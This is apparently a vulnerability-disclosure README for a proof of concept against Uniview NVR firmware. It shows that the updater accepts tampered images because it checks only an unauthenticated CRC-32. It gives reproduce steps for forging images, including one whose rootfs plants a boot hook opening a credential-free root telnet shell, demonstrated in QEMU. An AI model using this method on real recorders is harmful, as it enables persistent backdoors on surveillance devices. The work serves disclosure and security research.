# PoC — Uniview NVR302-08S-P8 (B11-21): update images the vendor updater accepts although they were modified

The updater `/usr/bin/update` only compares a CRC-32 over `Program.bin[0x1000:]` with the
decimal string in the (uncovered, unauthenticated) header. Two forgers change the image and
write a new CRC string; the emulated device's own updater then returns 0, and the second image's
rootfs boots with a root hook.

| File | Purpose |
|---|---|
| `unpack_latest.py` | parse the `Program.bin` header and component table, rebuild the YAFFS2 sub-images |
| `forge_b11_21.py` | image D: `Program.forged.bin` (33 bytes changed: a string in `activex.img`, version strings, CRC field) |
| `forge_rootfs_b11_21.py` | image F: `Program.forged_rootfs.bin` (squashfs rootfs inside `program.img` repacked with a boot hook) |
| `forge_result.json`, `forge_rootfs_result.json` | outputs of the two forgers for the archived runs (md5/CRC of every image tested) |
| `emu/make_initramfs.py` | build the initramfs from an extracted rootfs plus the PoC files (`boot` = forged-rootfs demo) |
| `emu/run_vm.py` | boot it with `qemu-system-arm -M virt` and capture the serial console (`--net`: forward guest port 2323 and log in) |
| `emu/guest/` | guest-side scripts: `bootstrap.sh` (rdinit), `poc.sh` (check matrix), `poc_boot.sh` (hook demo), `cat.sh` (`/proc/board_type` stand-in), `modprobe.sh` |
| `emu/evidence/check/` | console log, QEMU argv, result and PoC excerpt of the archived check run (2026-12-28 22:31 CST) |
| `emu/evidence/forged_boot/` | same for the run that boots the rootfs re-extracted from image F, plus the host-side `backdoor_transcript.txt` (2026-12-28 22:32 CST) |
| `screenshots_src/` | text and rendering spec behind each screenshot of the report |
| `emu/evidence/SHA256SUMS` | checksums of everything above |

## Reproduce (on the Tsinghua server)

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
W=$(mktemp -d)                                     # scratch, delete afterwards
7z x -y -o$W/outer 'downloads/batch_11/uniview/NVR302-08S-P8(02.11).zip' >/dev/null
7z x -y -o$W/latest "$W/outer"/*/'Latest version'/*.zip >/dev/null    # Program.bin + md5.txt
python3 -I poc/unpack_latest.py $W/latest/Program.bin $W/parts        # table + YAFFS2 files
unsquashfs -d $W/rootfs $W/parts/program/rootfs.fs                     # non-root: rc 2 is expected
python3 -I poc/forge_b11_21.py $W/latest/Program.bin $W/forge          # image D, ~11 s
python3 -I poc/forge_rootfs_b11_21.py $W/latest/Program.bin $W/rootfs $W/forge2   # image F, ~35 s
# 1) updater check matrix on the genuine firmware userland
mkdir $W/files
cp $W/latest/Program.bin $W/forge/Program.forged.bin $W/forge/hdr_stale.bin $W/forge/hdr_old.bin \
   $W/forge2/Program.forged_rootfs.bin $W/files/
python3 -I poc/emu/make_initramfs.py $W/rootfs poc/emu/guest $W/files $W/poc.cpio.gz
python3 -I poc/emu/run_vm.py $W/poc.cpio.gz $W/vm 330                  # one VM, exits by itself (~70 s)
# 2) boot the rootfs re-extracted from image F, connect to the planted listener
python3 -I poc/unpack_latest.py $W/forge2/Program.forged_rootfs.bin $W/fparts >/dev/null
unsquashfs -d $W/tree_f $W/fparts/program/rootfs.fs                    # rc 2 expected
mkdir $W/empty
python3 -I poc/emu/make_initramfs.py $W/tree_f poc/emu/guest $W/empty $W/poc5.cpio.gz boot
python3 -I poc/emu/run_vm.py $W/poc5.cpio.gz $W/vm5 300 --net          # ~60 s
sed -n '/B11-21 POC BEGIN/,/Requesting system reboot/p' $W/vm/console.log | tr -d '\r'
cat $W/vm5/backdoor_transcript.txt
rm -rf $W
```

## Expected result 1 — vendor `update -local /tmp -check`, run inside the guest (`poc.sh`)

| Image | exit | meaning |
|---|---|---|
| A original as shipped | 254 (-2) | version gate: same version, "not need update!" |
| A2 original payload, version strings lowered | 254 (-2) | older version refused as well |
| B original payload, version strings raised, CRC untouched | 0 | header is freely editable |
| C 38 payload bytes changed, CRC string stale | 252 (-4) | `update check crc failed.` |
| D forged (same bytes, CRC recomputed) | 0 | **accepted** |
| F forged (rootfs repacked with boot hook, CRC recomputed) | 0 | **accepted** |

The script then runs `update -local /tmp all -force` (the command `main-cgi` issues) on F: the
check passes and the updater starts on the first sub-image (`update uImage......`), then fails
because the emulated board has no NAND (`/dev/mk_mt_cmd_dev`) and reboots. The write itself is
not shown.

## Expected result 2 — the forged rootfs boots (`poc_boot.sh`)

During the vendor boot `/sbin/rc` starts `b11_poc_hook.sh`, which writes
`hook ran: Uid: 0 0 0 0 …` to `/tmp` and starts `telnetd -p 2323 -l /usr/bin/b11_poc_shell.sh`.
`run_vm.py --net` connects to the forwarded port without any credential and stores the shell
transcript (`grep ^Uid /proc/self/status` → `Uid: 0 0 0 0`).

## What image F contains

`program.img` is a raw YAFFS2 image; its `rootfs.fs` data chunks are overwritten in place with a
repacked squashfs of the same size (27,000,832 bytes), so all YAFFS tags and the component table
stay valid. The repack adds `usr/bin/b11_poc_hook.sh`, `usr/bin/b11_poc_shell.sh` and two lines in
`sbin/rc`. `mksquashfs` 4.7.5 (xz + ARM BCJ filter) is about 0.6 MB larger than the vendor's
squashfs, so the optional browser-plugin installer `program/www/ActiveX/UwareWebPlayer.exe` is left
out to fit. Ownership is normalised to root and xattrs are not carried over (non-root extraction);
all other components of the package are byte-identical to the vendor's.

## Limits

- The guest runs the vendor userland on a stock Debian kernel; vendor kernel modules (HAL, MTD)
  are absent. `/proc/board_type` is answered by a `cat` shim with the model under test, and a
  `modprobe` stub makes the vendor boot script continue. No vendor ELF is modified.
- The HTTP upload of `main-cgi` is not exercised (administrator login and `core` are needed), and
  the physical flash write is not shown.
